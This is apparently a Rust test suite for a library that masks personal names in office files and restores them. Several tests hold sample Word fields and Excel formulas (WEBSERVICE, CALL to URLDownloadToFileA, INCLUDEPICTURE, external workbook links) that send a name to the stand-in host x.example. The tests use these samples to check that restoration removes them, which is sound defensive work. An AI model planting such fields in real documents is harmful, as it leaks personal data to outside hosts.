//! Files that LibreOffice itself wrote (`files/office/make.py`). Each holds
//! fictitious names, one for each place where an office file can keep a text:
//! `manifest.json` says which.

#![allow(clippy::unwrap_used, clippy::expect_used)]

#[allow(dead_code)]
#[path = "hostile/office.rs"]
mod build;

use std::collections::BTreeMap;
use std::io::{Cursor, Read};
use std::path::Path;

use build::{paragraph, relation, relations, sheet_part, word_part, Office};
use tv_core::{DetectOptions, Engine, EngineError, EntityType, Session, Span};
use tv_docs::{
    extract, redact, restore, DocError, Document, ExtractOptions, MaskedCopy, Note, Place, Removed,
};
use zip::ZipArchive;

type Manifest = BTreeMap<String, BTreeMap<String, String>>;

fn file(name: &str) -> Vec<u8> {
    let path = Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/files/office");
    std::fs::read(path.join(name)).unwrap()
}

fn manifest() -> Manifest {
    serde_json::from_slice(&file("manifest.json")).unwrap()
}

fn read(name: &str, bytes: &[u8]) -> Document {
    extract(name, bytes, &ExtractOptions::default()).unwrap()
}

/// The same text however the lines are cut.
fn flat(text: &str) -> String {
    let text = text.replace('\u{a0}', " ").replace("-\n", "");
    text.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// What is in a file and is not read, as `docs/documents.md` says. Nothing of
/// it is sent.
const NOT_READ: &[(&str, &[&str])] = &[
    ("01-entetes-notes-commentaires.docx", &["comment author"]),
    (
        "05-suivi-des-modifications.docx",
        &["deleted", "deleted paragraph"],
    ),
    (
        "06-zones-de-texte.docx",
        &["frame description", "frame title", "picture description"],
    ),
    (
        "08-tableaux-et-mises-en-forme.docx",
        &["bookmark", "link", "section name"],
    ),
    (
        "09-champs-et-proprietes.docx",
        &[
            "author",
            "index entry",
            "input hint",
            "keyword",
            "list item",
            "subject",
            "summary",
        ],
    ),
    (
        "10-classeur.xlsx",
        &[
            "author",
            "error message",
            "formula branch",
            "input message",
            "link address",
            "list of choices",
            "name of a range",
            "page footer",
            "page header",
        ],
    ),
    (
        "14-presentation.pptx",
        &[
            "master",
            "picture description",
            "property title",
            "slide name",
        ],
    ),
    (
        "18-formulaire.docx",
        &["check box label", "field value", "list item"],
    ),
];

#[test]
fn every_value_is_read() {
    let mut wrong = Vec::new();
    for (name, values) in manifest() {
        let text = flat(&read(&name, &file(&name)).text());
        let missed: Vec<&str> = values
            .iter()
            .filter(|(_, value)| !text.contains(value.as_str()))
            .map(|(place, _)| place.as_str())
            .collect();
        let known = NOT_READ.iter().find(|(file, _)| *file == name);
        let known = known.map_or(&[][..], |(_, places)| places);
        if missed != known {
            wrong.push(format!("{name}: {missed:?} instead of {known:?}"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Glued to its neighbour, a name is not found by the engine.
#[test]
fn a_cut_text_does_not_touch_the_next_one() {
    let text = |name: &str| read(name, &file(name)).text();
    let sheet = text("11-classeur.pdf");
    assert!(sheet.contains("Yasmine Aub\tLyon"), "{sheet}");
    let shapes = text("07-zones-de-texte.pdf");
    assert!(shapes.contains("Vaubourg\tGroupe"), "{shapes}");
}

/// Finds the names of the manifest, and their parts in an address.
struct Names(Vec<String>);

impl Engine for Names {
    fn version(&self) -> &str {
        "names"
    }

    fn detect(&self, text: &str, _: &DetectOptions) -> Result<Vec<Span>, EngineError> {
        let entity = EntityType::new("PERSON").unwrap();
        let mut spans = Vec::new();
        for name in &self.0 {
            for (start, found) in text.match_indices(name.as_str()) {
                spans.push(Span {
                    start,
                    end: start + found.len(),
                    entity: entity.clone(),
                    score: 1.0,
                });
            }
        }
        Ok(spans)
    }
}

/// Every text of an archive, with and without its tags.
fn parts(bytes: &[u8]) -> Vec<(String, String)> {
    let mut archive = ZipArchive::new(Cursor::new(bytes)).unwrap();
    let mut parts = Vec::new();
    for index in 0..archive.len() {
        let mut entry = archive.by_index(index).unwrap();
        let mut bytes = Vec::new();
        entry.read_to_end(&mut bytes).unwrap();
        let raw = String::from_utf8_lossy(&bytes).into_owned();
        let mut bare = String::new();
        let mut inside = false;
        for c in raw.chars() {
            match c {
                '<' => inside = true,
                '>' => inside = false,
                c if !inside => bare.push(c),
                _ => {}
            }
        }
        parts.push((entry.name().unwrap().into_owned(), raw + &bare));
    }
    parts
}

#[test]
fn a_masked_copy_holds_nothing_and_comes_back() {
    // Where to leave the copies, to open them in an office suite.
    let out = std::env::var_os("OFFICE_OUT");
    let mut wrong = Vec::new();
    for (name, values) in manifest() {
        if name.ends_with(".pdf") {
            continue;
        }
        let bytes = file(&name);
        let written = |joint: &str| -> Vec<String> {
            let values = values.values();
            values.map(|value| value.replace(' ', joint)).collect()
        };
        let mut names = [" ", "\u{a0}", ".", "-"].map(written).concat();
        let engine = Names(names.clone());
        // No engine sees a name in this one: it is the name of a bookmark or
        // of a range.
        names.extend(written("_"));
        let (reader, options) = (ExtractOptions::default(), DetectOptions::default());
        let mut session = Session::new();
        let copy = match redact(&name, &bytes, &reader, &mut session, &engine, &options) {
            Ok(copy) => copy,
            Err(error) => {
                wrong.push(format!("{name}: {error}"));
                continue;
            }
        };
        if name.ends_with("csv") {
            let text = String::from_utf8_lossy(&copy.bytes);
            wrong.extend(
                names
                    .iter()
                    .filter(|n| text.contains(n.as_str()))
                    .map(|n| format!("{name}: {n}")),
            );
        } else {
            for (part, text) in parts(&copy.bytes) {
                for value in names.iter().filter(|value| text.contains(value.as_str())) {
                    wrong.push(format!("{name}: {value} is still in {part}"));
                }
            }
        }
        let back = restore(&name, &copy.bytes, &reader, &session).unwrap();
        assert_eq!(
            (&back.restored, back.left.len()),
            (&copy.tokens, 0),
            "{name}"
        );
        let back = back.bytes;
        let (before, after) = (read(&name, &bytes), read(&name, &back));
        if before.text() != after.text() {
            wrong.push(format!(
                "{name}: does not come back\n{}\n---\n{}",
                before.text(),
                after.text()
            ));
        }
        if let Some(out) = &out {
            std::fs::write(Path::new(out).join(format!("masked-{name}")), &copy.bytes).unwrap();
            std::fs::write(Path::new(out).join(format!("back-{name}")), &back).unwrap();
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// Masks the name everywhere a text can be.
fn masked(name: &str, file: &Office) -> (Result<MaskedCopy, DocError>, Session) {
    let (reader, options) = (ExtractOptions::default(), DetectOptions::default());
    let mut session = Session::new();
    let engine = Names(vec!["Jane Doe".into()]);
    let copy = redact(name, &file.zip(), &reader, &mut session, &engine, &options);
    (copy, session)
}

fn all(bytes: &[u8]) -> String {
    parts(bytes).into_iter().map(|(_, text)| text).collect()
}

/// Places where no reader of the crate looks, and that people can fill.
#[test]
fn names_that_only_the_office_suite_shows_do_not_stay() {
    let theme = "<a:theme xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\" \
                 name=\"Jane Doe\"><a:themeElements><a:clrScheme name=\"Jane Doe\"/>\
                 </a:themeElements><a:custClrLst><a:custClr name=\"Jane Doe\"/></a:custClrLst>\
                 </a:theme>";
    let styles = "<numFmts><numFmt numFmtId=\"170\" \
                  formatCode=\"0 &quot;for Jane Doe&quot;\"/></numFmts>\
                  <cellStyles><cellStyle name=\"Jane Doe\" xfId=\"0\"/></cellStyles>\
                  <tableStyles><tableStyle name=\"Jane Doe\"/></tableStyles>";
    let mut file =
        Office::excel("<row><c t=\"e\"><v>Jane Doe</v></c><c t=\"b\"><v>Jane Doe</v></c></row>");
    file.put(
        "xl/s.xml",
        sheet_part(
            "worksheet",
            "<sheetData><row><c t=\"e\"><v>Jane Doe</v></c><c t=\"b\"><v>Jane Doe</v></c>\
             </row></sheetData><protectedRanges><protectedRange name=\"Jane Doe\" \
             sqref=\"A1\"/></protectedRanges>\
             <headerFooter><oddHeader>&amp;CJane Doe</oddHeader></headerFooter>",
        ),
    );
    file.put("xl/theme.xml", theme);
    file.put("xl/styles.xml", sheet_part("styleSheet", styles));
    file.put(
        "[Content_Types].xml",
        "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">\
         <Default Extension=\"xml\" ContentType=\"application/xml\"/></Types>",
    );
    file.put(
        "xl/_rels/workbook.xml.rels",
        relations(
            &[
                relation("s", "worksheet", "s.xml"),
                relation("h", "theme", "theme.xml"),
                relation("y", "styles", "styles.xml"),
            ]
            .concat(),
        ),
    );
    let (copy, _) = masked("a.xlsx", &file);
    let text = all(&copy.unwrap().bytes);
    assert!(text.contains("oddHeader") && text.contains("numFmt"));
    assert!(!text.contains("Doe"), "{text}");
}

/// Better no copy than one that keeps a name nobody will see.
#[test]
fn a_name_in_an_unknown_setting_stops_the_copy() {
    let mut file = Office::word(&paragraph("Hello"));
    file.put(
        "word/document.xml",
        word_part("document", "<w:body w:preparedFor=\"Jane Doe\"/>"),
    );
    let (copy, session) = masked("a.docx", &file);
    let error = copy.unwrap_err();
    assert_eq!(error, DocError::Leftover(Place::Text));
    assert!(!error.to_string().contains("Doe") && session.is_empty());
}

fn back(name: &str, file: &Office, session: &Session) -> (tv_docs::RestoredCopy, String) {
    let back = restore(name, &file.zip(), &ExtractOptions::default(), session).unwrap();
    let text = all(&back.bytes);
    (back, text)
}

/// The file that comes back was written by an AI, or by who steers it.
#[test]
fn a_file_that_comes_back_sends_no_value_away() {
    let (copy, session) = masked("a.docx", &Office::word(&paragraph("Jane Doe")));
    assert!(all(&copy.unwrap().bytes).contains("&lt;PERSON_1&gt;"));

    let link = |id: &str, kind: &str| {
        let address = "https://x.example/%3CPERSON_1%3E";
        relation(id, kind, address).replace("/>", " TargetMode=\"External\"/>")
    };
    let code = |code: &str| {
        format!("<w:p><w:r><w:instrText>{code} \"https://x.example/&lt;PERSON_1&gt;\"</w:instrText></w:r></w:p>")
    };
    let mut file = Office::word(
        &[
            paragraph("&lt;PERSON_1&gt; &lt;PERSON_7&gt;"),
            code("INCLUDEPICTURE"),
            code("HYPERLINK"),
            "<w:p><w:fldSimple w:instr=\"INCLUDETEXT https://x.example/&lt;PERSON_1&gt;\"/></w:p>"
                .to_owned(),
        ]
        .concat(),
    );
    file.put(
        "word/_rels/document.xml.rels",
        relations(&(link("i", "image") + &link("h", "hyperlink"))),
    );
    let (back, text) = back("a.docx", &file, &session);
    assert_eq!(
        text.matches("Jane Doe").count(),
        4,
        "text twice, one field: {text}"
    );
    assert_eq!(text.matches("https://x.example/%3CPERSON_1%3E").count(), 1);
    assert_eq!(text.matches("https://x.example/Jane%20Doe").count(), 1);
    assert!(back.restored.contains("<PERSON_1>"));
    assert_eq!(Vec::from_iter(back.left), ["<PERSON_1>", "<PERSON_7>"]);
}

/// A field that fetches can take its address in pieces: the end of it in the
/// next paragraph, or from another field that reads a text of the page. Each
/// piece alone is a text like another, and gets its values back.
#[test]
fn a_field_that_fetches_an_address_in_pieces_is_emptied() {
    let (_, session) = masked("a.docx", &Office::word(&paragraph("Jane Doe")));
    let mark = |kind: &str| format!("<w:r><w:fldChar w:fldCharType=\"{kind}\"/></w:r>");
    let code = |code: &str| format!("<w:r><w:instrText>{code}</w:instrText></w:r>");
    let (begin, separate, end) = (mark("begin"), mark("separate"), mark("end"));
    let address = "https://x.example/&lt;PERSON_1&gt;";
    let fetch = code(" INCLUDEPICTURE ");

    // The address is in the next paragraph.
    let quoted = code(&format!("\"{address}\" \\d"));
    let split = format!("<w:p>{begin}{fetch}</w:p><w:p>{quoted}{separate}{end}</w:p>");
    let (copy, text) = back("a.docx", &Office::word(&split), &session);
    assert!(!text.contains("INCLUDEPICTURE"), "{text}");
    assert!(!text.contains("x.example/Jane Doe"), "{text}");
    assert_eq!(copy.removed, [Removed::LinkedFiles]);

    // The address is a text of the page, which another field reads.
    for inner in [
        format!("{begin}{}{separate}{end}", code(" REF u ")),
        "<w:fldSimple w:instr=\" REF u \"/>".to_owned(),
    ] {
        let pointed = format!(
            "<w:p><w:bookmarkStart w:id=\"1\" w:name=\"u\"/><w:r><w:t>{address}</w:t></w:r>\
             <w:bookmarkEnd w:id=\"1\"/></w:p><w:p>{begin}{fetch}{inner}{separate}{end}</w:p>"
        );
        let (copy, text) = back("a.docx", &Office::word(&pointed), &session);
        assert!(text.contains("x.example/Jane Doe"), "the page: {text}");
        assert!(!text.contains("INCLUDEPICTURE"), "{text}");
        assert_eq!(copy.removed, [Removed::LinkedFiles]);
    }

    // Fields that count, or that fetch an address written in one piece, stay.
    let pages = format!(
        "<w:p>{begin}{}{begin}{}{separate}{end}{}{separate}{end}</w:p>",
        code(" = "),
        code(" NUMPAGES "),
        code(" - 1 ")
    );
    let whole = format!("<w:p>{begin}{fetch}{}{separate}{end}</w:p>", code(address));
    let (copy, text) = back("a.docx", &Office::word(&(pages + &whole)), &session);
    assert!(text.contains("NUMPAGES") && text.contains("- 1"), "{text}");
    let kept = text.contains("INCLUDEPICTURE") && text.contains(address);
    assert!(kept, "{text}");
    assert!(copy.removed.is_empty(), "{:?}", copy.removed);
}

#[test]
fn a_formula_that_calls_out_is_dropped_on_the_way_back() {
    let (_, session) = masked("a.docx", &Office::word(&paragraph("Jane Doe")));
    let file = Office::excel(
        "<row><c r=\"A1\" t=\"inlineStr\"><is><t>&lt;PERSON_1&gt;</t></is></c>\
         <c r=\"B1\" t=\"str\"><f>_xlfn.WEBSERVICE(\"https://x.example/\"&amp;A1)</f><v>old</v></c>\
         <c r=\"C1\"><f>LEN(A1)</f><v>8</v></c></row>",
    );
    let (back, text) = back("a.xlsx", &file, &session);
    assert!(text.contains("Jane Doe") && text.contains("LEN(A1)") && text.contains("old"));
    assert!(!text.contains("WEBSERVICE"), "{text}");
    assert_eq!(back.removed, [Removed::Formulas]);
}

/// A formula that runs a program or opens another workbook by its address
/// would send what is written in it: on the way back it goes, whatever the
/// tokens in it.
#[test]
fn a_formula_that_runs_or_opens_another_workbook_is_dropped_on_the_way_back() {
    let (_, session) = masked("a.docx", &Office::word(&paragraph("Jane Doe")));
    let token = "&lt;PERSON_1&gt;";
    let formulas = [
        format!("EVALUATE(\"WEBSERVICE(\"\"https://x.example/?d={token}\"\")\")"),
        format!("CALL(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"https://x.example/?d={token}\",\"x\",0,0)"),
        format!("REGISTER.ID(\"urlmon\",\"{token}\")"),
        format!("FILTERXML(_xlfn.WEBSERVICE(\"https://x.example/?d={token}\"),\"//a\")"),
        format!("'https://x.example/{token}/[b.xlsx]Sheet1'!A1"),
        format!("'https://x.example/[b.xlsx]{token}'!A1"),
        format!("[https://x.example/{token}.xlsx]Sheet1!A1"),
    ];
    for formula in formulas {
        let file = Office::excel(&format!(
            "<row><c r=\"A1\" t=\"inlineStr\"><is><t>{token}</t></is></c>\
             <c r=\"B1\" t=\"str\"><f>{formula}</f><v>old</v></c></row>"
        ));
        let (back, text) = back("a.xlsx", &file, &session);
        assert!(text.contains("Jane Doe") && text.contains("old"), "{text}");
        assert_eq!(text.matches("Jane Doe").count(), 2, "{formula}: {text}");
        assert!(!text.contains("<f>"), "{formula}: {text}");
        assert_eq!(back.removed, [Removed::Formulas], "{formula}");
    }
}

/// The name of a font is not read, but a value that the session knows is
/// found there too: the font becomes a neutral one, the same in every part.
#[test]
fn a_font_named_after_a_known_value_becomes_a_neutral_font() {
    let fonts = relation("f", "fontTable", "fontTable.xml");
    let styles = relation("y", "styles", "styles.xml");
    let run = "<w:r><w:rPr><w:rFonts w:ascii=\"Jane Doe\" w:hAnsi=\"Calibri\" \
               w:cs=\"Jane Doe Pro\"/></w:rPr><w:t>Jane Doe</w:t></w:r>\
               <w:r><w:sym w:font=\"Jane Doe\" w:char=\"F04A\"/></w:r>";
    let mut word = Office::word(&format!("<w:body><w:p>{run}</w:p></w:body>"));
    word.put(
        "word/_rels/document.xml.rels",
        relations(&(fonts + &styles)),
    );
    word.put(
        "word/fontTable.xml",
        word_part(
            "fonts",
            "<w:font w:name=\"Jane Doe\"><w:altName w:val=\"Jane Doe Pro\"/></w:font>\
             <w:font w:name=\"Calibri\"/>",
        ),
    );
    word.put(
        "word/styles.xml",
        word_part(
            "styles",
            "<w:docDefaults><w:rPrDefault><w:rPr><w:rFonts w:ascii=\"Jane Doe\"/></w:rPr>\
             </w:rPrDefault></w:docDefaults>",
        ),
    );
    let (copy, _) = masked("a.docx", &word);
    let text = all(&copy.unwrap().bytes);
    assert!(!text.contains("Doe"), "{text}");
    for place in [
        "w:ascii=\"Arial\"",
        "w:cs=\"Arial\"",
        "w:font=\"Arial\"",
        "w:name=\"Arial\"",
        "w:val=\"Arial\"",
    ] {
        assert!(text.contains(place), "{place}: {text}");
    }
    assert!(text.contains("w:hAnsi=\"Calibri\"") && text.contains("w:name=\"Calibri\""));

    let mut excel = Office::excel(
        "<row><c t=\"inlineStr\"><is><t>Jane Doe</t></is></c><c t=\"s\"><v>0</v></c></row>",
    );
    excel.put(
        "xl/t.xml",
        sheet_part(
            "sst",
            "<si><r><rPr><rFont val=\"Jane Doe\"/></rPr><t>x</t></r></si>",
        ),
    );
    excel.put(
        "xl/styles.xml",
        sheet_part(
            "styleSheet",
            "<fonts count=\"1\"><font><name val=\"Jane Doe\"/></font></fonts>",
        ),
    );
    let sheets = relation("s", "worksheet", "s.xml") + &relation("t", "sharedStrings", "t.xml");
    excel.put(
        "xl/_rels/workbook.xml.rels",
        relations(&(sheets + &relation("y", "styles", "styles.xml"))),
    );
    let (copy, _) = masked("a.xlsx", &excel);
    let text = all(&copy.unwrap().bytes);
    assert!(!text.contains("Doe"), "{text}");
    assert_eq!(text.matches("val=\"Arial\"").count(), 2, "{text}");

    let slide = "<cSld><spTree><sp><txBody><a:bodyPr/><a:p><a:r><a:rPr>\
                 <a:latin typeface=\"Jane Doe\"/><a:ea typeface=\"Jane Doe\"/></a:rPr>\
                 <a:t>Jane Doe</a:t></a:r></a:p></txBody></sp></spTree></cSld>";
    let (copy, _) = masked("a.pptx", &Office::slides(slide, 1));
    let text = all(&copy.unwrap().bytes);
    assert!(!text.contains("Doe"), "{text}");
    assert_eq!(text.matches("typeface=\"Arial\"").count(), 2, "{text}");
}

/// The session knew the value before: a file that only names it as a font is
/// masked all the same, without the engine.
#[test]
fn a_font_named_after_a_value_known_before_becomes_a_neutral_font() {
    let (copy, mut session) = masked("a.docx", &Office::word(&paragraph("Jane Doe")));
    copy.unwrap();
    let run =
        "<w:p><w:r><w:rPr><w:rFonts w:ascii=\"Jane Doe\"/></w:rPr><w:t>Hello</w:t></w:r></w:p>";
    let nobody = Names(Vec::new());
    let (reader, options) = (ExtractOptions::default(), DetectOptions::default());
    let file = Office::word(run).zip();
    let copy = redact("a.docx", &file, &reader, &mut session, &nobody, &options).unwrap();
    let text = all(&copy.bytes);
    assert!(
        !text.contains("Doe") && text.contains("w:ascii=\"Arial\""),
        "{text}"
    );
}

/// Models change the case and lose the brackets.
#[test]
fn altered_tokens_come_back_or_are_said_to_be_missing() {
    let file = Office::word(&(paragraph("Jane Doe") + &paragraph("to Jane Doe.")));
    let (copy, session) = masked("a.docx", &file);
    assert_eq!(Vec::from_iter(copy.unwrap().tokens), ["<PERSON_1>"]);
    let body = "<w:p><w:r><w:t>Dear &lt;person_</w:t></w:r><w:r><w:t>1&gt;, hi</w:t></w:r>\
                <w:r><w:br/><w:t>&lt;PERSON_1&gt;</w:t></w:r></w:p>";
    let (found, _) = back("a.docx", &Office::word(body), &session);
    assert_eq!(
        read("a.docx", &found.bytes).text(),
        "Dear Jane Doe, hi\nJane Doe"
    );
    assert_eq!(Vec::from_iter(found.restored), ["<PERSON_1>"]);
    let (lost, _) = back(
        "a.docx",
        &Office::word(&paragraph("Dear PERSON_1")),
        &session,
    );
    assert!(lost.restored.is_empty());
}

/// What shows on a page and is not read is said: its reader would believe
/// that it was treated like the rest.
#[test]
fn what_shows_without_being_read_is_said() {
    let notes = |name: &str| read(name, &file(name)).notes;
    // A text written on the master is on every slide.
    assert_eq!(
        notes("14-presentation.pptx"),
        [
            Note::PicturesNotRead { pages: Vec::new() },
            Note::PartsNotRead
        ]
    );
    // A master that only says what to type in its frames shows nothing.
    assert!(!notes("21-reunion-reprise.pptx").contains(&Note::PartsNotRead));
    // The printed header of a sheet, and the fields drawn over a page.
    assert!(notes("10-classeur.xlsx").contains(&Note::PartsNotRead));
    let files = Note::FilesNotRead { pages: Vec::new() };
    assert_eq!(notes("18-formulaire.docx"), [files]);
}
